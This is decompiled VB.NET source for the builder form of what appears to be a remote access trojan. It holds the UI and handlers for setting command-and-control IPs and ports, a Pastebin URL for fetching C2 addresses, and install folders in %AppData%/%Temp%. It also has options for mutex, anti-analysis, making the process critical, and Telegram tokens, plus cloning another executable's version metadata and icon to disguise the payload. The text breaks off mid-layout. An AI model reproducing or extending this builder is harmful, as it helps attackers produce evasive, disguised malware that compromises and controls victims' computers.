Imports dnlib.DotNet
Imports dnlib.DotNet.Emit
Imports Server
Imports Server.Algorithm
Imports Server.Helper
Imports Server.Properties
Imports System
Imports System.Collections
Imports System.Collections.Generic
Imports System.ComponentModel
Imports System.Diagnostics
Imports System.Drawing
Imports System.IO
Imports System.Linq
Imports System.Runtime.CompilerServices
Imports System.Security.Cryptography
Imports System.Security.Cryptography.X509Certificates
Imports System.Text
Imports System.Threading.Tasks
Imports System.Windows.Forms
Imports Toolbelt.Drawing
Imports Vestris.ResourceLib

Namespace Server.Forms
    Public Class FormBuilder
        Inherits Form
        ' Methods
        Public Sub New()
            Me.InitializeComponent
        End Sub

        Private Sub BtnAddIP_Click(ByVal sender As Object, ByVal e As EventArgs)
            Try 
                Using enumerator As IEnumerator = Me.listBoxIP.Items.GetEnumerator
                    Do While enumerator.MoveNext
                        Me.textIP.Text = Me.textIP.Text.Replace(" ", "")
                        If CStr(enumerator.Current).Equals(Me.textIP.Text) Then
                            Return
                        End If
                    Loop
                End Using
                Me.listBoxIP.Items.Add(Me.textIP.Text.Replace(" ", ""))
                Me.textIP.Clear
            Catch obj1 As Object
            End Try
        End Sub

        Private Sub BtnAddPort_Click(ByVal sender As Object, ByVal e As EventArgs)
            Try 
                Convert.ToInt32(Me.textPort.Text.Trim)
                Using enumerator As IEnumerator = Me.listBoxPort.Items.GetEnumerator
                    Do While enumerator.MoveNext
                        If CStr(enumerator.Current).Equals(Me.textPort.Text.Trim) Then
                            Return
                        End If
                    Loop
                End Using
                Me.listBoxPort.Items.Add(Me.textPort.Text.Trim)
                Me.textPort.Clear
            Catch obj1 As Object
            End Try
        End Sub

        Private Sub BtnAssembly_CheckedChanged(ByVal sender As Object, ByVal e As EventArgs)
            If Me.btnAssembly.Checked Then
                Me.btnClone.Enabled = True
                Me.txtProduct.Enabled = True
                Me.txtDescription.Enabled = True
                Me.txtCompany.Enabled = True
                Me.txtCopyright.Enabled = True
                Me.txtTrademarks.Enabled = True
                Me.txtOriginalFilename.Enabled = True
                Me.txtOriginalFilename.Enabled = True
                Me.txtProductVersion.Enabled = True
                Me.txtFileVersion.Enabled = True
            Else
                Me.btnClone.Enabled = False
                Me.txtProduct.Enabled = False
                Me.txtDescription.Enabled = False
                Me.txtCompany.Enabled = False
                Me.txtCopyright.Enabled = False
                Me.txtTrademarks.Enabled = False
                Me.txtOriginalFilename.Enabled = False
                Me.txtOriginalFilename.Enabled = False
                Me.txtProductVersion.Enabled = False
                Me.txtFileVersion.Enabled = False
            End If
        End Sub

        <AsyncStateMachine(GetType(<BtnBuild_Click>d__9))> _
        Private Sub BtnBuild_Click(ByVal sender As Object, ByVal e As EventArgs)
            Dim d__ As <BtnBuild_Click>d__9
            d__.<>t__builder = AsyncVoidMethodBuilder.Create
            d__.<>4__this = Me
            d__.<>1__state = -1
            d__.<>t__builder.Start(Of <BtnBuild_Click>d__9)(d__)
        End Sub

        Private Sub BtnClone_Click(ByVal sender As Object, ByVal e As EventArgs)
            Using dialog As OpenFileDialog = New OpenFileDialog
                dialog.Filter = "Executable (*.exe)|*.exe"
                If (dialog.ShowDialog = DialogResult.OK) Then
                    Dim versionInfo As FileVersionInfo = FileVersionInfo.GetVersionInfo(dialog.FileName)
                    Me.txtOriginalFilename.Text = If(versionInfo.InternalName <>  Nothing , versionInfo.InternalName, String.Empty)
                    Me.txtDescription.Text = If(versionInfo.FileDescription <>  Nothing , versionInfo.FileDescription, String.Empty)
                    Me.txtCompany.Text = If(versionInfo.CompanyName <>  Nothing , versionInfo.CompanyName, String.Empty)
                    Me.txtProduct.Text = If(versionInfo.ProductName <>  Nothing , versionInfo.ProductName, String.Empty)
                    Me.txtCopyright.Text = If(versionInfo.LegalCopyright <>  Nothing , versionInfo.LegalCopyright, String.Empty)
                    Me.txtTrademarks.Text = If(versionInfo.LegalTrademarks <>  Nothing , versionInfo.LegalTrademarks, String.Empty)
                    Dim fileMajorPart As Integer = versionInfo.FileMajorPart
                    Dim textArray1 As String() = New String() { versionInfo.FileMajorPart.ToString, ".", versionInfo.FileMinorPart.ToString, ".", versionInfo.FileBuildPart.ToString, ".", versionInfo.FilePrivatePart.ToString }
                    Me.txtFileVersion.Text = String.Concat(textArray1)
                    Dim textArray2 As String() = New String() { versionInfo.FileMajorPart.ToString, ".", versionInfo.FileMinorPart.ToString, ".", versionInfo.FileBuildPart.ToString, ".", versionInfo.FilePrivatePart.ToString }
                    Me.txtProductVersion.Text = String.Concat(textArray2)
                End If
            End Using
        End Sub

        Private Sub BtnIcon_Click(ByVal sender As Object, ByVal e As EventArgs)
            Using dialog As OpenFileDialog = New OpenFileDialog
                dialog.Title = "Choose Icon"
                dialog.Filter = "Icons Files(*.exe;*.ico;)|*.exe;*.ico"
                dialog.Multiselect = False
                If (dialog.ShowDialog = DialogResult.OK) Then
                    If dialog.FileName.ToLower.EndsWith(".exe") Then
                        Dim icon As String = Me.GetIcon(dialog.FileName)
                        Me.txtIcon.Text = icon
                        Me.picIcon.ImageLocation = icon
                    Else
                        Me.txtIcon.Text = dialog.FileName
                        Me.picIcon.ImageLocation = dialog.FileName
                    End If
                End If
            End Using
        End Sub

        Private Sub BtnRemoveIP_Click(ByVal sender As Object, ByVal e As EventArgs)
            If (Me.listBoxIP.SelectedItems.Count = 1) Then
                Me.listBoxIP.Items.Remove(Me.listBoxIP.SelectedItem)
            End If
        End Sub

        Private Sub BtnRemovePort_Click(ByVal sender As Object, ByVal e As EventArgs)
            If (Me.listBoxPort.SelectedItems.Count = 1) Then
                Me.listBoxPort.Items.Remove(Me.listBoxPort.SelectedItem)
            End If
        End Sub

        Private Sub Builder_Load(ByVal sender As Object, ByVal e As EventArgs)
            Me.comboBoxFolder.SelectedIndex = 0
            If (Settings.Default.IP.Length = 0) Then
                Me.listBoxIP.Items.Add("127.0.0.1")
            End If
            If (Settings.Default.Pastebin.Length = 0) Then
                Me.txtPastebin.Text = "https://pastebin.com/raw/s14cUU5G"
            End If
            Try 
                Dim separator As String() = New String() { "," }
                Dim str As String
                For Each str In Settings.Default.Ports.Split(separator, StringSplitOptions.None)
                    If Not String.IsNullOrWhiteSpace(str) Then
                        Me.listBoxPort.Items.Add(str.Trim)
                    End If
                Next
            Catch obj1 As Object
            End Try
            Try 
                Dim textArray2 As String() = New String() { "," }
                Dim str2 As String
                For Each str2 In Settings.Default.IP.Split(textArray2, StringSplitOptions.None)
                    If Not String.IsNullOrWhiteSpace(str2) Then
                        Me.listBoxIP.Items.Add(str2.Trim)
                    End If
                Next
            Catch obj2 As Object
            End Try
            If (Settings.Default.Mutex.Length = 0) Then
                Me.txtMutex.Text = Me.getRandomCharacters
            End If
        End Sub

        Private Sub checkBox1_CheckedChanged(ByVal sender As Object, ByVal e As EventArgs)
            If Me.checkBox1.Checked Then
                Me.checkBox1.Text = "ON"
                Me.textFilename.Enabled = True
                Me.comboBoxFolder.Enabled = True
            Else
                Me.checkBox1.Text = "OFF"
                Me.textFilename.Enabled = False
                Me.comboBoxFolder.Enabled = False
            End If
        End Sub

        Private Sub CheckBox2_CheckedChanged(ByVal sender As Object, ByVal e As EventArgs)
            If Me.chkPastebin.Checked Then
                Me.txtPastebin.Enabled = True
                Me.textIP.Enabled = False
                Me.textPort.Enabled = False
                Me.listBoxIP.Enabled = False
                Me.listBoxPort.Enabled = False
                Me.btnAddIP.Enabled = False
                Me.btnAddPort.Enabled = False
                Me.btnRemoveIP.Enabled = False
                Me.btnRemovePort.Enabled = False
            Else
                Me.txtPastebin.Enabled = False
                Me.textIP.Enabled = True
                Me.textPort.Enabled = True
                Me.listBoxIP.Enabled = True
                Me.listBoxPort.Enabled = True
                Me.btnAddIP.Enabled = True
                Me.btnAddPort.Enabled = True
                Me.btnRemoveIP.Enabled = True
                Me.btnRemovePort.Enabled = True
            End If
        End Sub

        Private Sub ChkIcon_CheckedChanged(ByVal sender As Object, ByVal e As EventArgs)
            If Me.chkIcon.Checked Then
                Me.txtIcon.Enabled = True
                Me.btnIcon.Enabled = True
            Else
                Me.txtIcon.Enabled = False
                Me.btnIcon.Enabled = False
            End If
        End Sub

        Private Sub chkObfu_CheckedChanged(ByVal sender As Object, ByVal e As EventArgs)
        End Sub

        Protected Overrides Sub Dispose(ByVal disposing As Boolean)
            If (disposing AndAlso (Not Me.components Is Nothing)) Then
                Me.components.Dispose
            End If
            MyBase.Dispose(disposing)
        End Sub

        Private Function GetIcon(ByVal path As String) As String
            Try 
                Dim str As String = (Path.GetTempFileName & ".ico")
                Using stream As FileStream = New FileStream(str, FileMode.Create)
                    IconExtractor.Extract1stIconTo(path, stream)
                End Using
                Return str
            Catch obj1 As Object
            End Try
            Return ""
        End Function

        Public Function getRandomCharacters() As String
            Dim builder As New StringBuilder
            Dim i As Integer = 1
            Do While (i <= New Random().Next(10, 20))
                Dim num2 As Integer = Me.random.Next(0, "口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又一丨丶丿乙亅龠龍龜鼻齊黽鼎鼓鼠黃黍黑黹魚鳥鹵鹿麥麻馬骨高髟鬥鬯鬲鬼面革韋韭音頁風飛食首香金長門阜隶隹雨靑非見角言谷豆豕豸貝赤走足身車辛辰辵邑酉釆里竹米糸缶网羊羽老而耒耳聿肉臣自至臼舌舛舟艮色艸虍虫血行衣襾玄玉瓜瓦甘生用田疋疒癶白皮皿目矛矢石示禸禾穴立心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬".Length)
                builder.Append("口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又一丨丶丿乙亅龠龍龜鼻齊黽鼎鼓鼠黃黍黑黹魚鳥鹵鹿麥麻馬骨高髟鬥鬯鬲鬼面革韋韭音頁風飛食首香金長門阜隶隹雨靑非見角言谷豆豕豸貝赤走足身車辛辰辵邑酉釆里竹米糸缶网羊羽老而耒耳聿肉臣自至臼舌舛舟艮色艸虍虫血行衣襾玄玉瓜瓦甘生用田疋疒癶白皮皿目矛矢石示禸禾穴立心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬".Chars(num2))
                i += 1
            Loop
            Return builder.ToString
        End Function

        Private Sub InitializeComponent()
            Me.components = New Container
            Dim manager As New ComponentResourceManager(GetType(FormBuilder))
            Me.groupBox1 = New GroupBox
            Me.btnRemoveIP = New Button
            Me.btnAddIP = New Button
            Me.listBoxIP = New ListBox
            Me.textIP = New TextBox
            Me.label1 = New Label
            Me.btnRemovePort = New Button
            Me.btnAddPort = New Button
            Me.listBoxPort = New ListBox
            Me.chkPastebin = New CheckBox
            Me.label6 = New Label
            Me.textPort = New TextBox
            Me.label2 = New Label
            Me.groupBox2 = New GroupBox
            Me.comboBoxFolder = New ComboBox
            Me.checkBox1 = New CheckBox
            Me.label3 = New Label
            Me.label4 = New Label
            Me.groupBox3 = New GroupBox
            Me.label17 = New Label
            Me.numDelay = New NumericUpDown
            Me.label16 = New Label
            Me.pictureBox1 = New PictureBox
            Me.chkBdos = New CheckBox
            Me.label5 = New Label
            Me.chkAnti = New CheckBox
            Me.toolTip1 = New ToolTip(Me.components)
            Me.tabControl1 = New TabControl
            Me.tabPage1 = New TabPage
            Me.pictureBox2 = New PictureBox
            Me.tabPage3 = New TabPage
            Me.tabPage2 = New TabPage
            Me.tabPage4 = New TabPage
            Me.groupBox4 = New GroupBox
            Me.btnClone = New Button
            Me.btnAssembly = New CheckBox
            Me.label14 = New Label
            Me.label13 = New Label
            Me.label12 = New Label
            Me.label11 = New Label
            Me.label10 = New Label
            Me.label9 = New Label
            Me.label7 = New Label
            Me.label8 = New Label
            Me.tabPage5 = New TabPage
            Me.groupBox5 = New GroupBox
            Me.chkIcon = New CheckBox
            Me.label15 = New Label
            Me.txtIcon = New TextBox
            Me.btnIcon = New Button
            Me.picIcon = New PictureBox
            Me.tabPage6 = New TabPage
            Me.groupBox6 = New GroupBox
            Me.tbchatid = New TextBox
            Me.btnBuild = New Button
            Me.tbtoken = New TextBox
            Me.chkObfu = New CheckBox
            Me.txtPastebin = New TextBox
            Me.txtGroup = New TextBox
            Me.txtMutex = New TextBox
            Me.textFilename = New TextBox
            Me.txtFileVersion = New TextBox
            Me.txtProductVersion = New TextBox
            Me.txtOriginalFilename = New TextBox
            Me.txtTrademarks = New TextBox
            Me.txtCopyright = New TextBox
            Me.txtCompany = New TextBox
            Me.txtDescription = New TextBox
            Me.txtProduct = New TextBox
            Me.label18 = New Label
            Me.label19 = New Label
            Me.groupBox1.SuspendLayout
            Me.groupBox2.SuspendLayout
            Me.numDelay.BeginInit
            DirectCast(Me.pictureBox1, ISupportInitialize).BeginInit
            Me.tabControl1.SuspendLayout
            Me.tabPage1.SuspendLayout
            DirectCast(Me.pictureBox2, ISupportInitialize).BeginInit
            Me.tabPage3.SuspendLayout
            Me.tabPage2.SuspendLayout
            Me.tabPage4.SuspendLayout
            Me.groupBox4.SuspendLayout
            Me.tabPage5.SuspendLayout
            Me.groupBox5.SuspendLayout
            DirectCast(Me.picIcon, ISupportInitialize).BeginInit
            Me.tabPage6.SuspendLayout
            MyBase.SuspendLayout
            Me.groupBox1.Controls.Add(Me.btnRemoveIP)
            Me.groupBox1.Controls.Add(Me.btnAddIP)
            Me.groupBox1.Controls.Add(Me.listBoxIP)
            Me.groupBox1.Controls.Add(Me.textIP)
            Me.groupBox1.Controls.Add(Me.label1)
            Me.groupBox1.Controls.Add(Me.btnRemovePort)
            Me.groupBox1.Controls.Add(Me.btnAddPort)
            Me.groupBox1.Controls.Add(Me.listBoxPort)
            Me.groupBox1.Controls.Add(Me.chkPastebin)
            Me.groupBox1.Controls.Add(Me.txtPastebin)
            Me.groupBox1.Controls.Add(Me.label6)
            Me.groupBox1.Controls.Add(Me.textPort)
            Me.groupBox1.Controls.Add(Me.label2)
            Me.groupBox1.Location = New Point(4, 12)
            Me.groupBox1.Margin = New Padding(2)
            Me.groupBox1.Name = "groupBox1"
            Me.groupBox1.Padding = New Padding(2)
            Me.groupBox1.Size = New Size(&H187, &H11C)
            Me.groupBox1.TabIndex = 1
            Me.groupBox1.TabStop = False
            Me.groupBox1.Text = "Connection"
            Me.btnRemoveIP.Font = New Font("Microsoft Sans Serif", 8!, FontStyle.Regular, GraphicsUnit.Point, 0)
            Me.btnRemoveIP.Location = New Point(&H7F, &H65)
            Me.btnRemoveIP.Margin = New Padding(2)
            Me.btnRemoveIP.Name = "btnRemoveIP"
            Me.btnRemoveIP.Size = New Size(&H1D, &H11)
            Me.btnRemoveIP.TabIndex = &H12
            Me.btnRemoveIP.Text = "-"
            Me.btnRemoveIP.UseVisualStyleBackColor = True
            AddHandler Me.btnRemoveIP.Click, New EventHandler(AddressOf Me.BtnRemoveIP_Click)
            Me.btnAddIP.Font = New Font("Microsoft Sans Serif", 8!, FontStyle.Regular, GraphicsUnit.Point, 0)
            Me.btnAddIP.Location = New Point(&H30, &H65)
            Me.btnAddIP.Margin = New Padding(2)
            Me.btnAddIP.Name = "btnAddIP"
            Me.btnAddIP.Size = New Size(&H1D, &H11)
            Me.btnAddIP.TabIndex = &H11
            Me.btnAddIP.Text = "+"
            Me.btnAddIP.UseVisualStyleBackColor = True
            AddHandler Me.btnAddIP.Click, New EventHandler(AddressOf Me.BtnAddIP_Click)
            Me.listBoxIP.FormattingEnabled = True
            Me.listBoxIP.Location = New Point(&H30, &H2B)
            Me.listBoxIP.Margin = New Padding(2)
            Me.listBoxIP.Name = "listBoxIP"
            Me.listBoxIP.Size = New Size(&H6D, &H38)
            Me.listBoxIP.TabIndex = &H10
            Me.textIP.Location = New Point(&H30, &H16)
            Me.textIP.Margin = New Padding(2)
            Me.textIP.Name = "textIP"
            Me.textIP.Size = New Size(&H6D, 20)
            Me.textIP.TabIndex = 15
            Me.label1.AutoSize = True
            Me.label1.Location = New Point(12, &H18)
            Me.label1.Margin = New Padding(2, 0, 2, 0)
            Me.label1.Name = "label1"
            Me.label1.Size = New Size(30, 13)
            Me.label1.TabIndex = 14
            Me.label1.Text = "DNS"
            Me.btnRemovePort.Font = New Font("Microsoft Sans Serif", 8!, FontStyle.Regular, GraphicsUnit.Point, 0)
            Me.btnRemovePort.Location = New Point(320, &H65)
            Me.btnRemovePort.Margin = New Padding(2)
            Me.btnRemovePort.Name = "btnRemovePort"
            Me.btnRemovePort.Size = New Size(&H1D, &H11)
            Me.btnRemovePort.TabIndex = 13
            Me.btnRemovePort.Text = "-"
            Me.btnRemovePort.UseVisualStyleBackColor = True
            AddHandler Me.btnRemovePort.Click, New EventHandler(AddressOf Me.BtnRemovePort_Click)
            Me.btnAddPort.Font = New Font("Microsoft Sans Serif", 8!, FontStyle.Regular, GraphicsUnit.Point, 0)
            Me.btnAddPort.Location = New Point(&HF1, &H65)
            Me.btnAddPort.Margin = New Padding(2)
            Me.btnAddPort.Name = "btnAddPort"
            Me.btnAddPort.Size = New Size(&H1D, &H11)
            Me.btnAddPort.TabIndex = 12
            Me.btnAddPort.Text = "+"
            Me.btnAddPort.UseVisualStyleBackColor = True
            AddHandler Me.btnAddPort.Click, New EventHandler(AddressOf Me.BtnAddPort_Click)
            Me.listBoxPort.FormattingEnabled = True
            Me.listBoxPort.Location = New Point(&HF1, &H2B)
            Me.listBoxPort.Margin = New Padding(2)
            Me.listBoxPort.Name = "listBoxPort"
            Me.listBoxPort.Size = New Size(&H6D, &H38)
            Me.listBoxPort.TabIndex = 10
            Me.chkPastebin.AutoSize = True
            Me.chkPastebin.Location = New Point(15, 200)
            Me.chkPastebin.Margin = New Padding(2)
            Me.chkPastebin.Name = "chkPastebin"
            Me.chkPastebin.Size = New Size(&H59, &H11)
            Me.chkPastebin.TabIndex = 9
            Me.chkPastebin.Text = "Use Pastebin"
            Me.toolTip1.SetToolTip(Me.chkPastebin, "IP:PORT .. Example 127.0.0.1:6606")
            Me.chkPastebin.UseVisualStyleBackColor = True
            AddHandler Me.chkPastebin.CheckedChanged, New EventHandler(AddressOf Me.CheckBox2_CheckedChanged)
            Me.label6.AutoSize = True
            Me.label6.Location = New Point(9, &HE7)
            Me.label6.Margin = New Padding(2, 0, 2, 0)
            Me.label6.Name = "label6"
            Me.label6.Size = New Size(&H30, 13)
            Me.label6.TabIndex = 7
            Me.label6.Text = "Pastebin"
            Me.textPort.Location = New Point(&HF1, &H16)
            Me.textPort.Margin = New Padding(2)
            Me.textPort.Name = "textPort"
            Me.textPort.Size = New Size(&H6D, 20)
            Me.textPort.TabIndex = 6
            Me.label2.AutoSize = True
            Me.label2.Location = New Point(&HCD, &H18)
            Me.label2.Margin = New Padding(2, 0, 2, 0)
            Me.label2.Name = "label2"
            Me.label2.Size = New Size(&H1A, 13)
            Me.label2.TabIndex = 3
            Me.label2.Text = "Port"
            Me.groupBox2.BackgroundImage = DirectCast(manager.GetObject("groupBox2.BackgroundImage"), Image)
            Me.groupBox2.BackgroundImageLayout = ImageLayout.Stretch
            Me.groupBox2.Controls.Add(Me.comboBoxFolder)
            Me.groupBox2.Controls.Add(Me.checkBox1)
            Me.groupBox2.Controls.Add(Me.textFilename)
            Me.groupBox2.Controls.Add(Me.label3)
            Me.groupBox2.Controls.Add(Me.label4)
            Me.groupBox2.ForeColor = Color.White
            Me.groupBox2.Location = New Point(4, 11)
            Me.groupBox2.Margin = New Padding(2)
            Me.groupBox2.Name = "groupBox2"
            Me.groupBox2.Padding = New Padding(2)
            Me.groupBox2.Size = New Size(390, &H11D)
            Me.groupBox2.TabIndex = 7
            Me.groupBox2.TabStop = False
            Me.groupBox2.Text = "Install"
            Me.comboBoxFolder.DropDownStyle = ComboBoxStyle.DropDownList
            Me.comboBoxFolder.Enabled = False
            Me.comboBoxFolder.FormattingEnabled = True
            Dim items As Object() = New Object() { "%AppData%", "%Temp%" }
            Me.comboBoxFolder.Items.AddRange(items)
            Me.comboBoxFolder.Location = New Point(&H45, &HDE)
            Me.comboBoxFolder.Margin = New Padding(2)
            Me.comboBoxFolder.Name = "comboBoxFolder"
            Me.comboBoxFolder.Size = New Size(&HB6, &H15)
            Me.comboBoxFolder.TabIndex = 8
            Me.checkBox1.AutoSize = True
            Me.checkBox1.BackColor = Color.Transparent
            Me.checkBox1.ForeColor = Color.Black
            Me.checkBox1.Location = New Point(7, &H8F)
            Me.checkBox1.Margin = New Padding(2)
            Me.checkBox1.Name = "checkBox1"
            Me.checkBox1.Size = New Size(&H2E, &H11)
            Me.checkBox1.TabIndex = 7
            Me.checkBox1.Text = "OFF"
            Me.checkBox1.UseVisualStyleBackColor = False
            AddHandler Me.checkBox1.CheckedChanged, New EventHandler(AddressOf Me.checkBox1_CheckedChanged)
            Me.label3.AutoSize = True
            Me.label3.BackColor = Color.Transparent
            Me.label3.ForeColor = Color.Black
            Me.label3.Location = New Point(7, &HE1)
            Me.label3.Margin = New Padding(2, 0, 2, 0)
            Me.label3.Name = "label3"
            Me.label3.Size = New Size(&H24, 13)
            Me.label3.TabIndex = 3
            Me.label3.Text = "Folder"
            Me.label4.AutoSize = True
            Me.label4.BackColor = Color.Transparent
            Me.label4.ForeColor = Color.Black
            Me.label4.Location = New Point(4, &HBC)
            Me.label4.Margin = New Padding(2, 0, 2, 0)
            Me.label4.Name = "label4"
            Me.label4.Size = New Size(&H31, 13)
            Me.label4.TabIndex = 4
            Me.label4.Text = "Filename"
            Me.groupBox3.BackColor = SystemColors.ActiveCaptionText
            Me.groupBox3.BackgroundImage = DirectCast(manager.GetObject("groupBox3.BackgroundImage"), Image)
            Me.groupBox3.BackgroundImageLayout = ImageLayout.Stretch
            Me.groupBox3.ForeColor = Color.White
            Me.groupBox3.Location = New Point(4, 11)
            Me.groupBox3.Margin = New Padding(2)
            Me.groupBox3.Name = "groupBox3"
            Me.groupBox3.Padding = New Padding(2)
            Me.groupBox3.Size = New Size(390, &H11D)
            Me.groupBox3.TabIndex = 9
            Me.groupBox3.TabStop = False
            Me.groupBox3.Text = "About"
            Me.label17.AutoSize = True
            Me.label17.Location = New Point(&H20C, &H2E)
            Me.label17.Margin = New Padding(2, 0, 2, 0)
            Me.label17.Name = "label17"
            Me.label17.Size = New Size(&H24, 13)
            Me.label17.TabIndex = &H10
            Me.label17.Text = "Group"
            Me.numDelay.Location = New Point(&H211, &H101)
            Me.numDelay.Margin = New Padding(2)
            Dim bits As Integer() = New Integer(4  - 1) {}
            bits(0) = &H3E7
            Me.numDelay.Maximum = New Decimal(bits)
            Dim numArray2 As Integer() = New Integer(4  - 1) {}
            numArray2(0) = 3
            Me.numDelay.Minimum = New Decimal(numArray2)
            Me.numDelay.Name = "numDelay"
            Me.numDelay.Size = New Size(&H38, 20)
            Me.numDelay.TabIndex = 15
            Dim numArray3 As Integer() = New Integer(4  - 1) {}
            numArray3(0) = 3
            Me.numDelay.Value = New Decimal(numArray3)
            Me.label16.AutoSize = True
            Me.label16.Location = New Point(&H20E, &HEC)
            Me.label16.Margin = New Padding(2, 0, 2, 0)
            Me.label16.Name = "label16"
            Me.label16.Size = New Size(&H53, 13)
            Me.label16.TabIndex = 14
            Me.label16.Text = "Delay (seconds)"
            Me.pictureBox1.Image = Resources.uac
            Me.pictureBox1.Location = New Point(&H279, &HC5)
            Me.pictureBox1.Margin = New Padding(2)
            Me.pictureBox1.Name = "pictureBox1"
            Me.pictureBox1.Size = New Size(&H20, &H20)
            Me.pictureBox1.SizeMode = PictureBoxSizeMode.AutoSize
            Me.pictureBox1.TabIndex = 13
            Me.pictureBox1.TabStop = False
            Me.chkBdos.AutoSize = True
            Me.chkBdos.Location = New Point(&H20E, &HCA)
            Me.chkBdos.Margin = New Padding(2)
            Me.chkBdos.Name = "chkBdos"
            Me.chkBdos.Size = New Size(&H62, &H11)
            Me.chkBdos.TabIndex = 12
            Me.chkBdos.Text = "Process Critical"
            Me.chkBdos.UseVisualStyleBackColor = True
            Me.label5.AutoSize = True
            Me.label5.Location = New Point(&H20C, &H67)
            Me.label5.Margin = New Padding(2, 0, 2, 0)
            Me.label5.Name = "label5"
            Me.label5.Size = New Size(&H24, 13)
            Me.label5.TabIndex = 10
            Me.label5.Text = "Mutex"
            Me.chkAnti.AutoSize = True
            Me.chkAnti.Location = New Point(&H20E, &HA9)
            Me.chkAnti.Margin = New Padding(2)
            Me.chkAnti.Name = "chkAnti"
            Me.chkAnti.Size = New Size(&H55, &H11)
            Me.chkAnti.TabIndex = 9
            Me.chkAnti.Text = "Anti Analysis"
            Me.chkAnti.UseVisualStyleBackColor = True
            Me.tabControl1.Appearance = TabAppearance.FlatButtons
            Me.tabControl1.Controls.Add(Me.tabPage1)
            Me.tabControl1.Controls.Add(Me.tabPage3)
            Me.tabControl1.Controls.Add(Me.tabPage2)
            Me.tabControl1.Controls.Add(Me.tabPage4)
            Me.tabControl1.Controls.Add(Me.tabPage5)
            Me.tabControl1.Controls.Add(Me.tabPage6)
            Me.tabControl1.Location = New Point(&H31C, &H10C)
            Me.tabControl1.Margin = New Padding(2)
            Me.tabControl1.Name = "tabControl1"
            Me.tabControl1.SelectedIndex = 0
            Me.tabControl1.Size = New Size(&H33, &H45)
            Me.tabControl1.TabIndex = 10
            Me.tabPage1.BackColor = Color.White
            Me.tabPage1.Controls.Add(Me.pictureBox2)
            Me.tabPage1.Controls.Add(Me.groupBox1)
            Me.tabPage1.ForeColor = SystemColors.ActiveCaptionText
            Me.tabPage1.Location = New Point(4, &H19)
            Me.tabPage1.Margin = New Padding(2)
            Me.tabPage1.Name = "tabPage1"
            Me.tabPage1.Padding = New Padding(2)
            Me.tabPage1.Size = New Size(&H2B, 40)
            Me.tabPage1.TabIndex = 0
            Me.tabPage1.Text = "Main"
            Me.pictureBox2.BackgroundImage = DirectCast(manager.GetObject("pictureBox2.BackgroundImage"), Image)
            Me.pictureBox2.BackgroundImageLayout = ImageLayout.Stretch
            Me.pictureBox2.Location = New Point(4, 2)
            Me.pictureBox2.Name = "pictureBox2"
            Me.pictureBox2.Size = New Size(&H187, &H127)
            Me.pictureBox2.TabIndex = 2
            Me.pictureBox2.TabStop = False
            Me.tabPage3.Controls.Add(Me.txtGroup)
            Me.tabPage3.Controls.Add(Me.groupBox3)
            Me.tabPage3.Controls.Add(Me.label17)
            Me.tabPage3.Controls.Add(Me.numDelay)
            Me.tabPage3.Controls.Add(Me.chkAnti)
            Me.tabPage3.Controls.Add(Me.label16)
            Me.tabPage3.Controls.Add(Me.label5)
            Me.tabPage3.Controls.Add(Me.pictureBox1)
            Me.tabPage3.Controls.Add(Me.chkBdos)
            Me.tabPage3.Controls.Add(Me.txtMutex)
            Me.tabPage3.Location = New Point(4, &H19)
            Me.tabPage3.Margin = New Padding(2)
            Me.tabPage3.Name = "tabPage3"
            Me.tabPage3.Padding = New Padding(2)
            Me.tabPage3.Size = New Size(&H2B, 40)
            Me.tabPage3.TabIndex = 2
            Me.tabPage3.Text = "About"
            Me.tabPage3.UseVisualStyleBackColor = True
            Me.tabPage2.Controls.Add(Me.groupBox2)
            Me.tabPage2.Location = New Point(4, &H19)
            Me.tabPage2.Margin = New Padding(2)
            Me.tabPage2.Name = "tabPage2"
            Me.tabPage2.Padding = New Padding(2)
            Me.tabPage2.Size = New Size(&H2B, 40)
            Me.tabPage2.TabIndex = 1
            Me.tabPage2.Text = "Install"
            Me.tabPage2.UseVisualStyleBackColor = True
            Me.tabPage4.Controls.Add(Me.groupBox4)
            Me.tabPage4.Location = New Point(4, &H19)
            Me.tabPage4.Margin = New Padding(2)
            Me.tabPage4.Name = "tabPage4"
            Me.tabPage4.Padding = New Padding(2)
            Me.tabPage4.Size = New Size(&H2B, 40)
            Me.tabPage4.TabIndex = 3
            Me.tabPage4.Text = "Assembly"
            Me.tabPage4.UseVisualStyleBackColor = True
            Me.groupBox4.BackgroundImage = DirectCast(manager.GetObject("groupBox4.BackgroundImage"), Image)
            Me.groupBox4.BackgroundImageLayout = ImageLayout.Stretch
            Me.groupBox4.Controls.Add(Me.btnClone)
            Me.groupBox4.Controls.Add(Me.btnAssembly)
            Me.groupBox4.Controls.Add(Me.txtFileVersion)
            Me.groupBox4.Controls.Add(Me.txtProductVersion)
            Me.groupBox4.Controls.Add(Me.txtOriginalFilename)
            Me.groupBox4.Controls.Add(Me.txtTrademarks)
            Me.groupBox4.Controls.Add(Me.txtCopyright)
            Me.groupBox4.Controls.Add(Me.txtCompany)
            Me.groupBox4.Controls.Add(Me.label14)
            Me.groupBox4.Controls.Add(Me.label13)
            Me.groupBox4.Controls.Add(Me.label12)
            Me.groupBox4.Controls.Add(Me.label11)
            Me.groupBox4.Controls.Add(Me.label10)
            Me.groupBox4.Controls.Add(Me.label9)
            Me.groupBox4.Controls.Add(Me.txtDescription)
            Me.groupBox4.Controls.Add(Me.label7)
            Me.groupBox4.Controls.Add(Me.txtProduct)
            Me.groupBox4.Controls.Add(Me.label8)
            Me.groupBox4.Font = New Font("Microsoft Sans Serif", 8.25!, FontStyle.Bold, GraphicsUnit.Point, 0)
            Me.groupBox4.ForeColor = Color.Black
            Me.groupBox4.Location = New Point(4, 11)
